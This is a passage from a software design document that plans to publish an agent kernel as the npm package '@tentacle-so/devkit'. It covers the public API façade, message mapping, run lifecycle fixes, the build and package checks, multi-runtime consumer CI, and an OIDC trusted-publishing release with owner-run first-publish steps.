| **S3b** | The compiled ESM + `.d.ts` build, the publish manifest, the `npm pack` contents check, the consumer CI on Node / Bun / workerd, the release workflow, the README, the changelog fragment | `M · cross-module` (build + CI, no runtime path of tentacle) · strong model, standard Review |

S3b needs S3a (it compiles the façade). Neither publishes anything. The first
publish is a separate step that the owner runs and approves («First publish»
below).

#### Load-bearing assumption

**Tentacle never consumes the devkit from npm: every tentacle import of the
kernel is a workspace import of its TypeScript source** (`"@tentacle/kernel":
"workspace:*"` in `packages/{core,providers,agent}/package.json`; `tsconfig.json:14-16`
maps `@tentacle/kernel`, `/zod` and `/internal/*` to `packages/kernel/src`). So
the published artifact can be a SEPARATE manifest. Its export map has only `.`
and `./zod`, and `./internal` is not in it. Tentacle keeps importing source,
with no build step in `bun run check`, typecheck or tests. If this were false
(some tentacle code resolving the kernel through `node_modules` to a built
`dist/`), every kernel change would need a rebuild before the gate, and
`./internal` would have to ship. Proof, run before any S3a code: `grep -rn
'@tentacle/kernel' packages/*/package.json apps/*/package.json` lists only
`workspace:*` deps (verified today: core, providers, agent). In addition, a
test in S3b asserts that the built manifest's `exports` keys are exactly `.`,
`./zod` and `./package.json`.

#### Decision 4: `./internal` does NOT ship (recommendation, with reasons)

The owner's decision: the hook API stays private. Only the shape remains open:
ship `./internal` in the tarball, or keep it workspace-only. **Recommendation:
workspace-only.** Tentacle imports the workspace source, as today. The
published package exports `.` and `./zod`, nothing else.

1. **Nobody needs it.** Tentacle's only consumer path is `workspace:*`
   (load-bearing assumption). A shipped `./internal` would serve only outside
   users, and those are exactly the users decision 4 does not want on the hooks.
2. **"Private" holds by structure, not by a promise.** Node, Bun, Deno and
   bundlers enforce an `exports` map: a deep import of a path that is not
   exported fails with `ERR_PACKAGE_PATH_NOT_EXPORTED`. A shipped
   `./internal` marked "not semver" would still be imported, and every 0.x
   minor would then break someone without notice. The owner's rule is that
   every break is written in the release notes, and an unpromised path cannot
   be written up honestly.
3. **The microtask-fitted hooks stay changeable** (S3 debt, finding 3 of the
   S2a review). `sizeRequest`, `wouldEndContinue`, `onRetry` and
   `resetsBudget` exist for a tentacle timing test, not for a product reason.
   Unpublished, they can be reshaped later without a 0.x break.
4. **Cost:** the published `dist/` still contains `loop.js`, `executor.js`
   and the rest, because the façade runs on them. They are files, not export
   paths. The API report (below) pins that no public `.d.ts` names a hook type.

Reversible: adding `./internal` later is additive. Removing a shipped one would
be a breaking change.

#### Preconditions (verified today)

- **Kernel entry = everything.** `packages/kernel/src/index.ts:12-34` holds 23
  `export *` lines, among them `loop.ts`, `executor.ts`, `round-plan.ts`,
  `event-queue.ts` and the provider internals. No façade file exists yet.
- **Tentacle imports kernel symbols from the root** in 7 files
  (`core/src/{model,tool,truncation,history-validity,image-file,attachments}.ts`,
  `agent/src/agent.ts:86`: `runLoop`, `runRound`, `timed`, `parseCallArguments`,
  `CANCELLED_TOOL_NOTE`, …). It uses 14 deep `@tentacle/kernel/internal/<file>`
  paths in the `providers/src` shims, `core/src/{dsml,tool-call-leak}.ts` and
  `agent/src/round-plan.ts`. No test outside `packages/kernel` imports the
  kernel (grep).
- **Internal `runAgent`** is `kernel/src/run.ts:72-130`. It starts lazily
  (the generator body runs on the first `next()`). `result` settles only at the
  end of the iteration (`:122`, `:124`), so an early `break` or no iteration
  leaves it pending forever (S3 debt, S2a review finding 4). It uses
  `Promise.withResolvers` (`:73`): ES2024, **missing on Node 20** (added in
  Node 22). It is the only such API in `kernel/src`: a grep for `withResolvers`,
  `fromAsync`, `groupBy`, `Promise.try`, `toBase64`/`fromBase64`,
  `RegExp.escape` and the Set methods found nothing else. `findLast` and `at`
  exist on Node ≥ 18.
- **`RunStopReason`** (`run.ts:34`) declares `"length"` and `"error"`, but
  nothing produces them. `stopOf` (`:132-143`) maps the four `LoopStopReason`s
  (`loop.ts:64`) to `end_turn | cancelled | max_rounds`. Errors are thrown
  (`:123-126`).
- **Events dropped**: `run.ts:119`. `usage` (`loop.ts:70-76`) is not forwarded,
  and there is no `result.usage`.
- **`runLoop` without `runTools`**: `loop.ts:593-601`. When the hook is
  missing, the round's tool calls stay unanswered and the loop goes on. The
  default `maxRounds` is −1 (`loop.ts:37`), so it never stops (S3 debt,
  finding 5 of the second S2a review).
- **`authorize` is optional and fails open**: `executor.ts:149` (optional
  field) and `:627-629` (`input.authorize ?? allowAll`). The kernel's `allowAll`
  is at `executor.ts:201`. `@tentacle/core` also exports an `allowAll`, which is
  a `PermissionRequester` (core tests use it: `core/test/permission.test.ts`
  and more). S2b review finding 2 (two `allowAll`s) and the second S2b review's
  finding 1 (`authorize` should be required).
- **A rejecting `run` hangs a group**: `executor.ts:565` (`void
  runPrepared(…).then(…)`, no catch). `runPrepared` is at `:667`. A call alone
  propagates the rejection. **`validate` runs outside the `try`**:
  `tool.ts:77` (`parseToolInput` → `tool.validate`) is before the `try` at
  `:81`. Both are finding 3 of the second S2b review.
- **Providers**: `OpenAIProviderConfig` `openai.ts:84-141` and
  `AnthropicProviderConfig` `anthropic.ts:79`ff. Retry is a wrapper,
  `RetryingModelProvider` (`retry.ts:167`). Its `RetryPolicy` (`retry.ts:92`)
  includes the test seams `sleep` and `random`. The typed errors are
  `ModelRequestError` / `ModelServerError` (`openai.ts:145`, `:167`),
  `ModelConnectionError` (`retry.ts:51`), `ModelStreamCutError`
  (`stream-cut.ts:26`), `ToolCallLeakError` (`tool-call-leak.ts:214`) and
  `ImageVerifyUnavailableError` (`images.ts:521`).
- **`KernelMessage`** (`model.ts:49-63`) has 7 fields. `attachments` sits on
  user OR tool messages. `reasoning` sits on assistant messages and is sent
  back only to the provider that produced it.
- **Zod**: `./zod` (`zod.ts`) uses `zod-to-json-schema` and classic v3
  schemas. The repo's zod 3.25.76 also ships `zod/v4/core` with `toJSONSchema`
  (`v4/core/to-json-schema.d.ts:82`) and `safeParse` (`v4/core/parse.d.ts:22`).
  Tentacle does not use `./zod` (only `kernel/test/tool.test.ts` does).
- **Build tooling**: TypeScript 5.7.2 (root `package.json:54`) has
  `rewriteRelativeImportExtensions`, which is needed because the kernel imports
  `./x.ts`. `tsconfig.base.json` sets `noEmit`,
  `allowImportingTsExtensions` and `types: ["bun"]`, so the build needs its
  own tsconfig.
- **CI**: `.github/workflows/test.yml` (Linux + Windows `bun run check`) and
  `build.yml` (binary builds, tags `v*`, `build.yml:25`). A `devkit-v*` tag does
  not match `v*`, so the devkit release does not fire the app release.
- **Repo**: public. The GitHub URL is already in tracked files (`README.md`,
  `SECURITY.md`), so `repository.url` adds no new personal detail. `LICENSE`
  (Apache-2.0) and `NOTICE` exist at the root.

#### Verified: npm trusted publishing and the first publish

Read 2026-12-27 on docs.npmjs.com: *Trusted publishing* (last edited
2026-10-06), *Generating provenance statements* (2026-05-04), `npm trust`
(2026-06-02), `npm stage` (2026-09-29).

- **The very first publish CANNOT go through trusted publishing.** A trusted
  publisher is configured in the package's settings on npmjs.com, and `npm
  trust` states: *"Package must exist: The package you're configuring must
  already exist on the npm registry."* No documented way configures one for a
  name that has never been published. **So the first version needs a one-time
  publish by the owner** (an interactive `npm publish` with 2FA on the owner's
  machine) or a one-time token. `npm stage publish` *"will allow you to create
  a new package if it does not exist"*, but it is still run by a person, and
  then approved with 2FA.
- **Requirements**: npm CLI ≥ 11.5.1, Node ≥ 22.14.0 on the publishing runner,
  and `permissions: id-token: write`. GitHub-hosted runners only (*"Self-hosted
  runners are not currently supported"*). Provenance is automatic with OIDC
  (*"you don't need to add the `--provenance` flag"*), but only from a PUBLIC
  repository for a PUBLIC package. `package.json` `repository.url` *"must
  exactly match your GitHub repository"*, and the match is case-sensitive.
- The trusted-publisher fields are fixed once saved. npm does not verify them
  on save. **A configuration that has no successful publish within 2 days
  expires.** Hardening: *Publishing access → "Require two-factor authentication
  and disallow tokens"*.

#### Design — S3a (kernel)

**1. The entry split.** `git mv packages/kernel/src/index.ts
packages/kernel/src/internal.ts`. The file content is unchanged: it is the
whole barrel tentacle uses. A new `packages/kernel/src/index.ts` becomes the
façade and is the public entry. In the kernel's own `package.json`, `exports`
gets `"./internal": "./src/internal.ts"` next to `.` (now the façade), `./zod`
and the existing `./internal/<file>` paths. The workspace `package.json` stays
`private: true`, because S3b publishes from a generated manifest (below). In
`tsconfig.json` `paths`, add `"@tentacle/kernel/internal":
["packages/kernel/src/internal.ts"]`. The existing `internal/*` pattern needs
a slash, so it does not collide. The 7 tentacle files that import the root
switch to `@tentacle/kernel/internal`: the specifier changes, the symbols do
not. Kernel tests that use internal symbols (`loop`, `contract`,
`frame-tools`, `tool`, `web-runtime`) import `../src/internal.ts`.
`web-runtime.test.ts` walks BOTH entries (`index.ts` and `internal.ts`).

**2. The façade (`packages/kernel/src/index.ts` + `src/devkit/*.ts`).** It
exports only the names below; the API report pins them.

```ts
// models — opaque: no ChatRequest / StreamEvent in the public types
interface Model { readonly id: string }                     // from the factories only
createOpenAICompatible(o: { baseURL: string; model: string; apiKey?: string; fetch?: typeof fetch;
  maxTokens?: number; temperature?: number; reasoningEffort?: "off" | "low" | "medium" | "high";
  retry?: RetryOptions | false }): Model
createAnthropic(o: { model: string; apiKey: string; baseURL?: string /* default https://api.anthropic.com/v1 */;
  fetch?: typeof fetch; maxTokens?: number; temperature?: number; retry?: RetryOptions | false }): Model
type RetryOptions = { maxAttempts?: number; baseDelayMs?: number; capDelayMs?: number;
  maxRetryAfterMs?: number; onRetry?: (info: RetryInfo) => void }   // RetryPolicy minus sleep/random

// messages
type ContentPart = { type: "text"; text: string } | { type: "image"; data: Uint8Array | string /* base64 */; mimeType: string };
type Message =
  | { role: "system"; content: string }
  | { role: "user"; content: string | ContentPart[] }
  | { role: "assistant"; content: string; toolCalls?: ToolCall[]; reasoning?: Reasoning }
  | { role: "tool"; toolCallId: string; content: string | ContentPart[]; isError?: boolean };
interface ToolCall { id: string; name: string; arguments: string }  // = the kernel's, raw JSON
declare const reasoningBrand: unique symbol; type Reasoning = { readonly [reasoningBrand]: true } // opaque: pass back unchanged

// tools
defineTool<I = unknown>(t: { name: string; description: string; parameters: JsonSchema;
  validate?(input: unknown): { ok: true; value: I } | { ok: false; error: string };
  run(input: I, ctx: { signal: AbortSignal; toolCallId: string }): Promise<string | { content: string; isError?: boolean }> }): Tool

// loop
runAgent(o: { model: Model; messages: readonly Message[]; tools?: readonly Tool[]; system?: string;
  maxRounds?: number; signal?: AbortSignal; temperature?: number;
  approve?: (call: ToolCall) => Promise<boolean | { deny: string }> }): AgentRun
interface AgentRun extends AsyncIterable<AgentEvent> { readonly result: Promise<AgentResult> }
interface AgentResult { messages: Message[]; stop: StopReason; usage: Usage }
type AgentEvent = { type: "text" | "reasoning"; delta: string } | { type: "tool_start"; call: ToolCall }
  | { type: "tool_result"; callId: string; content: string; isError: boolean }
  | { type: "usage"; usage: Usage } | { type: "turn_end"; stop: StopReason };
type StopReason = "end_turn" | "max_rounds" | "cancelled";
interface Usage { promptTokens: number; completionTokens: number; cachedPromptTokens?: number }
// errors (the same classes tentacle throws — re-exported, never redefined)
ModelRequestError, ModelServerError, ModelConnectionError, ModelStreamCutError, ToolCallLeakError,
ImageVerifyUnavailableError, DevkitUsageError /* new: misuse, e.g. a foreign Model, a second iteration */
```

Choices made here, at 0.x, with the reason for each:

- **`Model` is opaque.** The factories register their `ModelProvider` in a
  module-level `WeakMap<Model, ModelProvider>`. `runAgent` throws
  `DevkitUsageError` for a `Model` that is not in it. Exposing
  `ModelProvider` would freeze `ChatRequest` / `StreamEvent` under semver,
  and both change with tentacle's loop. A user-written provider is a later
  additive feature.
- **`retry` defaults on.** The default is `RetryingModelProvider` with the
  kernel defaults (3 attempts); `false` turns it off. There is no `retry`
  EVENT: a retry happens inside `provider.stream`, which the run does not see.
  `onRetry` is the hook. This differs from the eval's sketch, and the change is
  deliberate.
- **`StopReason` has three values.** The eval's `"length"` and `"error"` are
  never produced (preconditions). A model or transport error is thrown: the
  iterator throws and `result` rejects with the same error. A token budget is
  not offered in 0.1, so `max_token_budget` cannot happen. If it is ever
  reached anyway, `stopOf` maps it to `max_rounds`, with a test.
- **`approve`**: `true` → the kernel's allow-all authorizer. `false` → the
  call is answered as an error result, `"The user denied this tool call."`.
  `{ deny }` → the same, with that text. A throwing `approve` propagates and the
  run rejects (loud, fail-closed: the call never runs). With no `approve`,
  every call runs, as the eval's API says.
- **Tools run sequentially** (`kernelToolRound`: no `tool` facts, so every
  call is alone). Parallel tool execution is a later additive option.

**3. `Message` ↔ `KernelMessage` (the mapping, in `src/devkit/messages.ts`).**

| Public → kernel (in) | Kernel → public (`result.messages`, out) |
|---|---|
| `system` string → same. A `system` with ContentPart[] is not in the type; a JS caller that passes one gets `DevkitUsageError` before any request. | Kept, except the ONE message built from the `system` option, which is dropped so the caller can pass `result.messages` back with the same `system` without duplicating it. |
| `user` string → same. ContentPart[] → `content` = the text parts joined with `"\n"`, `attachments` = one `ImageRef` per image (`InlineImages.add`, sha-256). `string` data is base64, decoded with `atob`; bad base64 → `DevkitUsageError`. | A message with `attachments` → `[{text}, ...images]`: the text part (if non-empty), then each image with its BYTES from the run's `InlineImages` (`Uint8Array`) and its `mimeType`. Interleaving is NOT kept. The wire sends text and attachments as the provider orders them (`providers/images.ts`), so a round-trip gives the same REQUEST bytes. That is the property pinned. |
| `assistant` → `content`, `toolCalls` (only if non-empty), `reasoning` (the opaque value unwrapped to its `ReasoningRecord`). | `reasoning` wrapped opaque (never inspected by the caller), so Anthropic thinking / OpenAI reasoning echoes survive multi-turn. Empty `toolCalls` omitted. |
| `tool` → `toolCallId`, `isError` (only `true`), ContentPart[] → text + `attachments` as for user. | Same, reversed. |
| (the loop's own pushes: the empty-round nudge `CONTINUE_NUDGE`, the truncation re-ask note) | Returned as plain `user` messages: they are part of what the model saw, and dropping them would change the next request. Documented in the README. |

The mapping is a pure module with its own unit tests. "Lossless" is defined as
**the requests are the same**: `runAgent(result.messages + next)` sends exactly
the bytes that continuing the internal history would send. A test asserts this
on both providers.

**4. `runAgent` lifecycle (the S3 debt of finding 4 of the S2a review,
closed).** The run starts **eagerly**: `runAgent` begins driving the loop at
once, on a microtask. Events go into a FIFO with no size limit, and the
iterator reads from it. So:

- **The caller never iterates**: the run still completes, and `result`
  resolves with `messages`, `stop` and `usage`. Before, `await run.result`
  hung forever.
- **The caller `break`s or `return()`s early**: the iterator's `return()`
  aborts an internal `AbortController`. That controller is linked to the
  caller's `signal`, and it is what the loop and the tools get. The run stops
  at the next boundary (in-flight `fetch` and tools see the abort), and
  `result` resolves with `stop: "cancelled"` and the history so far, answered
  as the loop already answers a cancel (no half assistant message).
- **A second `[Symbol.asyncIterator]()`** → `DevkitUsageError`. A run is
  iterated once.
- **An error** rejects `result` and is re-thrown to an iterating consumer.
  `result`'s rejection is pre-handled (as `run.ts:74` does today), so a
  caller who only iterates gets no unhandled rejection.
- `Promise.withResolvers` → a local `deferred()` helper (Node 20).

Cost: events buffer when the consumer is slower than the model. Text deltas
are small, and tools wait for nothing from the consumer. The README says so.
Lazy start was rejected because it is exactly the hang above.

**5. Kernel hardening (the debt items; these touch code tentacle runs).**

| Debt | Fix | Tentacle-visible? |
|---|---|---|
| `runLoop` without `runTools` loops forever (`loop.ts:593`) | When `toolCalls.length > 0` and `hooks.runTools` is absent, throw `new Error("runLoop: the model called tools but no runTools hook is set")` **before** the round's tool calls are left unanswered. That point comes after `history_commit`, so the history is cut exactly as for any thrown round error, and `answerOutstandingCalls` (already in `executor.ts:794`) is what tentacle's existing catch uses. The type stays optional: a loop with no tools is a valid devkit loop. | No: tentacle always passes `runTools` (`agent.ts`). The goldens stay byte-identical. |
| `authorize` optional = fail open (`executor.ts:149`, `:627-629`) | `RoundInput.authorize` becomes REQUIRED. `authorizeOf` is deleted. `kernelToolRound` passes the allow-all explicitly, or the façade's `approve` authorizer. Deleting `authorize:` in `agent.ts:2716` is now a type error. | No behaviour change: tentacle passes it today. |
| Two `allowAll` exports | The kernel's becomes `authorizeAll` (`executor.ts:201`), exported only from `./internal`. Core's `allowAll` (a `PermissionRequester`) is untouched. A grep guard in `contract.test.ts`: no `export … allowAll` in `kernel/src`. | No. |
| A rejecting `run` hangs a group (`executor.ts:565`) | `runPrepared` (`:667`) catches a rejection from `input.run` and turns it into `{ content: "tool <name> failed: <error>", isError: true }`, the same text as `runTool` (`tool.ts:85`). So a call alone and a group behave the same, and the `void …then` can no longer leave an unsettled slot. | Unreachable today (`ToolRegistry.execute` catches). The goldens stay identical. |
| `validate` outside the `try` (`tool.ts:77`) | Move `parseToolInput` inside the `try`. A throwing validator → an error result, `invalid arguments for <name>: <error>`. | Tentacle does not use `KernelTool`. |
| Microtask-fitted hooks not frozen as public (finding 3 of the S2a review) | Closed by decision 4: `LoopHooks` / `RoundInput` are reachable only from `./internal`, which does not ship. The doc comment on `LoopHooks` (`loop.ts:118-129`) gets one line: *"Not public API (docs/feat/tentacle-devkit.md decision 4): `sizeRequest` / `wouldEndContinue` / `onRetry` / `resetsBudget` exist for await parity with `daemon/test/integration.test.ts:888` and the gated `agent-task-lane` golden (fixture as recorded at `8604b7492`, restored in S2a round 3)."* The API report fails if any public `.d.ts` reaches `loop.ts` or `executor.ts` types. | No. |

**Carried, not closed in S3 (each with its reason):**

- The group paths no test pins (the 7 mutants of finding 2 of the second S2b
  review). These are tentacle-only paths, since the façade never groups.
  Recommendation: their own `fix/kernel-group-pins` task, tentacle debt. S3
  does not run groups, so S3 cannot break them.
- The final report using fresh capabilities, which is still unpinned (a note
  of the third S2a review): tentacle-side, same task.
- The `ECONNREFUSED` flake on `localhost` mock servers (a note of the third
  S2a review): its own `fix` task (AGENTS §9 port class).
- No tool images (a tool that returns images), no parallel tools, no token
  budget, no custom `Model`, no `retry` / notice events, and no CJS build
  (ESM only): all later and additive at 0.x. They are listed in the README's
  "Not yet".
- Await parity at the hook boundary is argued, not pinned (S2b review finding
  1, a nit): unchanged by S3, because S3 adds no await to `loop.ts`.

#### Design — S3b (build, package, CI, release)

**6. Build (`scripts/devkit-build.ts`, `bun run devkit:build`).**

- `packages/kernel/tsconfig.build.json`: `files: ["src/index.ts",
  "src/zod.ts"]` (tsc emits only their import closure), `outDir: dist`,
  `rootDir: src`, `declaration: true`, `noEmit: false`,
  `allowImportingTsExtensions: false`, `rewriteRelativeImportExtensions:
  true`, `target: ES2022`, `module: ESNext`, `moduleResolution: Bundler`,
  `lib: ["ES2023", "DOM", "DOM.Iterable"]`, `types: []`, `strict` as the base.
  With `lib: ES2023` and no Bun types, an ES2024 or Bun-only API is a COMPILE
  error. This is the static guard that the Node 20 CI leg confirms at run
  time.
- The script empties `packages/kernel/.publish/` (gitignored), runs `tsc -p`
  into `.publish/dist`, copies the root `LICENSE` and `NOTICE` and
  `packages/kernel/README.md`, and writes `.publish/package.json` from
  `packages/kernel/publish.json` (committed: `name`, `version`, `description`,
  `keywords`) plus the fixed fields:
  `type: "module"`, `exports: { ".": { types, default }, "./zod": { types,
  default }, "./package.json": "./package.json" }`, `types`, `sideEffects:
  false`, `files: ["dist"]`, `engines: { node: ">=20" }`, `license:
  "Apache-2.0"`, `repository: { type: "git", url:
  "git+https://github.com/<owner>/tentacle.git", directory: "packages/kernel" }`
  (the exact case of the GitHub URL, as provenance requires; read from
  `git remote` in the script and asserted against a committed constant),
  `homepage`, `bugs`, `peerDependencies` + `peerDependenciesMeta` (Zod,
  optional), `publishConfig: { access: "public", provenance: true }`, and **no
  `dependencies`** (asserted).
- The devkit version is **independent** of tentacle's (0.17.0). It starts at
  `0.1.0` in `publish.json`. The release notes are
  `packages/kernel/CHANGELOG.md` (the devkit's own, Keep a Changelog). The
  release workflow refuses a tag with no `## [<version>]` section.
- Node 20 is end-of-life (2026-04-30). It is kept as the floor because the
  owner asked for "Node ≥ 20" and it costs one CI leg. The README says it is
  EOL.

**7. Zod adapters.** `./zod` stays the subpath. Most consumers in 2026 use Zod
4, and `zod-to-json-schema` does not support it, so the adapter moves to
`zod/v4/core`'s `toJSONSchema` + `safeParse`. That path exists in zod ≥ 3.25
(verified in 3.25.76) and, per Zod's library-author guidance, in 4.x
(**UNVERIFIED** here; the consumer CI installs zod 4 and proves it). Peer:
`zod: "^3.25.0 || ^4.0.0"`, optional. `zod-to-json-schema` is dropped from the
published peers. Today's v3 adapter stays only in `./internal`, if anything
needs it (nothing does). If `zod/v4/core` does not behave like this on zod 4,
**STOP**: ship `./zod` v3-only and record v4 as a follow-up.

**8. Pack check (`scripts/devkit-pack.ts`, `bun run devkit:pack`).** It runs
the build, then `npm pack --dry-run --json` in `.publish/`, and asserts:
- the file list is EXACTLY the committed `packages/kernel/pack-files.txt`
  (sorted; `dist/**/*.js` + `.d.ts`, `package.json`, `README.md`, `LICENSE`,
  `NOTICE`): no `src/`, no `test/`, no `.ts` other than `.d.ts`, no
  `internal.*`, no `.publish` leftovers;
- the unpacked size is under a committed cap (the measured size + 25%);
- `name === "@tentacle-so/devkit"` and the version matches `publish.json`.

`npm pack` needs npm, which ubuntu runners have. So the npm-backed check runs
in the devkit CI job and the release job, not in `bun run check`. In
`bun run check`, a Bun-only test (`scripts/test/devkit-manifest.test.ts`)
runs the manifest builder as a function and asserts the manifest fields and
the exports keys, with no tsc and no npm.

**9. API report (`packages/kernel/test/api-report.test.ts`, in `bun run
check`).**
- It uses the TypeScript compiler API in memory (no disk write). It runs a
  declaration-only emit of `src/index.ts` + `src/zod.ts` with the build
  options and collects the emitted `.d.ts` closure: the files reachable from
  the two entries' `.d.ts` imports. It normalises them (sorted by path,
  comments dropped) and compares with the committed
  `packages/kernel/api/devkit.api.d.ts`. `bun run devkit:api` rewrites it. A
  surface change is then a visible diff in the PR, and in the release notes
  (S3b's release job attaches `git diff devkit-v<prev> --
  packages/kernel/api/`).
- Plus two hard assertions that do not depend on the snapshot:
  1. The runtime export names of `src/index.ts` equal the allowlist above.
  2. No file of the closure is `loop`, `executor`, `round-plan`,
     `event-queue` or `internal`.
- Cost: a few seconds of tsc in one test file; acceptable in the parallel
  gate. **UNVERIFIED** until measured: if it exceeds ~10 s, the executor
  records the time.

**10. Consumer CI (`.github/workflows/devkit.yml`).** It triggers on push to
`main` and on `pull_request`, with paths `packages/kernel/**`,
`scripts/devkit-*`, the workflow itself and `bun.lock`.
- Job `pack` (ubuntu, Bun 1.4.5 + Node 24): `bun install --frozen-lockfile`,
  then `bun run devkit:pack` (build + contents check), then `npm pack` → the
  tarball is uploaded as an artifact.
- Job `consumer` (needs `pack`), matrix: **Node 20, 22, 24**, **Bun 1.4.5** and
  **workerd** (Cloudflare's runtime, via `miniflare`, pinned). It installs the
  TARBALL into `packages/kernel/consumer/` (committed: `package.json` with
  pinned `zod@4`, `miniflare`, `typescript`; no workspace link). Then:
  1. Typecheck the consumer with `skipLibCheck: false`, `moduleResolution:
     node16` AND `bundler`, `lib: ["ES2023"]`, `types: ["node"]` (a server
     consumer with no DOM lib).
  2. Run `consumer/journey.mjs`, which imports `@tentacle-so/devkit` and
     `@tentacle-so/devkit/zod`.
- The journey's SSE rounds and expectations live in ONE JSON fixture,
  `packages/kernel/test/fixtures/journey.json`, read both by
  `kernel/test/journey.test.ts` (source, in the gate) and by `journey.mjs`
  (compiled package, in CI), so the two cannot drift. On workerd, a module
  worker (bundled from the installed tarball with `bun build --target
  browser`) runs the same journey on a `fetch` call and returns its outcome
  as JSON.
- On Node, `node --test consumer/journey.mjs`. On Bun, `bun consumer/journey.mjs`.
- It also asserts that a deep import (`@tentacle-so/devkit/dist/loop.js`)
  fails with `ERR_PACKAGE_PATH_NOT_EXPORTED` on Node: decision 4, enforced.

**11. Release (`.github/workflows/devkit-release.yml`).** It triggers on push
of tags `devkit-v*` only.
- `permissions: { contents: read, id-token: write }` at job level, on
  `runs-on: ubuntu-latest` (GitHub-hosted), with `environment: npm`. The
  environment has a required reviewer, the owner: this is the human approval
  of every publish.
- Steps:
  1. Checkout at the tag. Set up Bun 1.4.5 and Node 24 (`registry-url:
     https://registry.npmjs.org`).
  2. Assert `npm --version` ≥ 11.5.1 (else `npm i -g npm@^11.5.1`) and Node ≥
     22.14.
  3. `bun install --frozen-lockfile`, then the kernel tests (`bun test
     packages/kernel`).
  4. `bun run devkit:pack`. Assert that tag == `devkit-v${publish.json
     version}` and that the `## [version]` section exists in
     `packages/kernel/CHANGELOG.md`.
  5. Run the consumer journey on Node 22 against the tarball.
  6. `npm publish --access public` from `.publish/`. Provenance is automatic
     with OIDC.
  7. Check that `npm view @tentacle-so/devkit@<v> dist.attestations` is
     non-empty.
  8. Create the GitHub release with the CHANGELOG section and the API-report
     diff vs the previous tag.
- **No `NODE_AUTH_TOKEN`, `NPM_TOKEN` or `secrets.*` anywhere.** A test
  (`scripts/test/devkit-release-workflow.test.ts`, in the gate) parses the
  YAML and asserts no `secrets.` reference, no `*_TOKEN` env, that
  `id-token: write` is present, that the trigger is the tag only, that
  `environment` is set, and that it runs on a GitHub-hosted runner.
- It can only run after the owner sets up trusted publishing («First
  publish»). Before that, `npm publish` fails with an auth error and nothing is
  published.

**12. README** (`packages/kernel/README.md`, shipped). It covers:
- what the devkit is (and the binding scope);
- the server-only rule for API keys, and the local-endpoint-in-browser caveat
  (CORS, tools in the browser);
- install, plus a `runAgent` example: a Hono route, with an image and a tool,
  on both factories;
- `Message` round-trips through `result` (and why `reasoning` is opaque);
- cancellation, `break`, and the eager start with its buffering;
- errors (the classes), `approve`, and Zod via `./zod`;
- runtimes tested (Node 20/22/24, Bun 1.4.5, workerd), with Node 20 EOL;
- the 0.x promise (breaking minors allowed, always in the CHANGELOG), "Not
  yet", and the licence.

No personal details, no internal endpoints, no model names.

**13. Changelog fragment**: `changelog.d/tentacle-devkit.added.md` (tentacle's
own changelog), in S3b: *"- **Embeddable agent devkit.** tentacle's agent core
— the loop, OpenAI-compatible and Anthropic streaming, images and tool calls
— is packaged as `@tentacle-so/devkit` (0.x), built and tested on Node, Bun
and workerd; publishing is a separate owner step."* The devkit's own
`packages/kernel/CHANGELOG.md` starts with `## [0.1.0]`.

#### First publish — the owner's exact steps (after S3b merges; never done by an agent)

The first version cannot use trusted publishing (verified above). There are two
ways; the second is recommended (Q1).

1. **Bootstrap the name.**
   - (a) Run `bun run devkit:pack` on the merged `main`, then `cd
     packages/kernel/.publish && npm login && npm publish --access public`
     (2FA OTP). This publishes `0.1.0` with no provenance.
   - (b) *Recommended:* publish a placeholder `0.0.0` (README-only package,
     same manifest name; `bun run devkit:pack --placeholder` builds it) by hand
     the same way. Then every real version, starting at `0.1.0`, comes from CI
     with provenance. After `0.1.0`, `npm deprecate @tentacle-so/devkit@0.0.0
     "placeholder"`.
2. On npmjs.com, open `@tentacle-so/devkit`, then **Settings → Trusted
   publishing → GitHub Actions**:
   - Organization or user: the repo's GitHub owner.
   - Repository: `tentacle`.
   - Workflow filename: `devkit-release.yml`.
   - Environment: `npm`.
   - Allowed: `npm publish`.
   Do this **only when the next tag is ready**, because the configuration
   expires after 2 days without a successful publish.
3. GitHub, in the repo: **Settings → Environments → New environment `npm`**.
   Set required reviewers to the owner, and the deployment branches/tags rule
   to tag pattern `devkit-v*`.
4. Bump `packages/kernel/publish.json` to `0.1.0` (or the next version) and
   add `## [0.1.0]` to `packages/kernel/CHANGELOG.md`. Merge, then `git tag
   devkit-v0.1.0 && git push origin devkit-v0.1.0`. Approve the `npm`
   environment run in Actions.
5. After the first green CI publish, on npmjs.com: **Settings → Publishing
   access → "Require two-factor authentication and disallow tokens"**. Revoke
   any token created for step 1 (step 1 needs none: `npm login` is an
   interactive session).

#### Files (dependency order)

**S3a:**
1. `packages/kernel/src/internal.ts` (`git mv` of `index.ts`).
2. `src/index.ts` (new façade).
3. `src/devkit/{model,messages,run,tool,errors}.ts` (new).
4. `src/run.ts` + `src/inline-images.ts`: their logic moves under
   `src/devkit/`; `run.ts` is deleted, its internal `RunAgent*` types go.
5. `src/loop.ts` (the `runTools` throw, the doc line).
6. `src/executor.ts` (`authorize` required, `authorizeAll`, the `runPrepared`
   catch).
7. `src/tool.ts` (`validate` in the `try`).
8. `src/zod.ts` (the v4 core adapter).
9. `packages/kernel/package.json` (`./internal` export, zod peer range).
10. `tsconfig.json` (`paths`).
11. The 7 tentacle importers: `core/src/{model,tool,truncation,history-validity,image-file,attachments}.ts`
    and `agent/src/agent.ts` (specifier only).
12. Kernel tests: `journey.test.ts` (re-pointed at the façade; scenario moved
    to `test/fixtures/journey.json`), the new `api-report.test.ts`,
    `devkit-run.test.ts`, `messages.test.ts`, and `loop.test.ts` /
    `tool.test.ts` / `contract.test.ts` / `web-runtime.test.ts` (imports, new
    cases).
13. `packages/kernel/api/devkit.api.d.ts` (generated).
14. A root `package.json` script, `devkit:api`.

**S3b:**
1. `packages/kernel/{tsconfig.build.json,publish.json,pack-files.txt,README.md,CHANGELOG.md}`.
2. `packages/kernel/consumer/{package.json,tsconfig.json,journey.mjs,worker.mjs}`.
3. `scripts/devkit-build.ts` and `scripts/devkit-pack.ts`.
4. Root `package.json` scripts `devkit:build` and `devkit:pack`.
5. `.gitignore` (`packages/kernel/.publish/`).
6. `.github/workflows/{devkit.yml,devkit-release.yml}`.
7. `scripts/test/{devkit-manifest,devkit-release-workflow}.test.ts`.
8. `changelog.d/tentacle-devkit.added.md`.

Biome must cover the new `.mjs` files (it lints JS).

#### Failure modes (and how each converges)

| Failure | Converges by |
|---|---|
| A tentacle file still imports an internal name from the façade root | `tsc` error (the name is gone from `.`). Caught at typecheck, not at run time. |
| The façade leaks a hook/loop type into its `.d.ts` | Api-report hard assertion 2 (no `loop` / `executor` / … file in the closure). |
| An accidental new public export | Api-report assertion 1 (allowlist) + the snapshot diff. |
